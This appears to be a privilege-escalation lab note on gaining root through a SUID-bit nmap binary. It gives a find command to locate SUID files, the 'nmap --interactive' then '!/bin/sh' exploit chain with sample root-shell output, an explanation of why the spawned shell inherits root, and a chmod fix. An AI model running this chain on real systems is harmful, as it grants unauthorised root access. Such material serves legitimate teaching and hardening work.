# SUID PrivEsc: nmap

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep nmap
```

Expected output:

```text
/usr/bin/nmap
```

# 2. Exploitation
the exploit command chain:

```bash
nmap --interactive

# once inside the nmap> prompt
!/bin/sh
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ nmap --interactive     <-- shell change

nmap> !/bin/sh

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command chain:

*   **`nmap`** -> scanning tool nmap - runs with root user privs

*   **`--interactive`** -> opens nmap interactive mode: the nmap cli: nmap>

*   **`!/bin/sh`** -> The `!` character is a built-in shell escape feature in nmap's interactive mode. It tells nmap: "Pause the scanner and execute the following string as a system command." Because the `nmap` process is running with SUID root privileges, any child process it spawns (in this case, the `/bin/sh` shell) inherits those root privileges (EUID=0). 

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /usr/bin/nmap
```
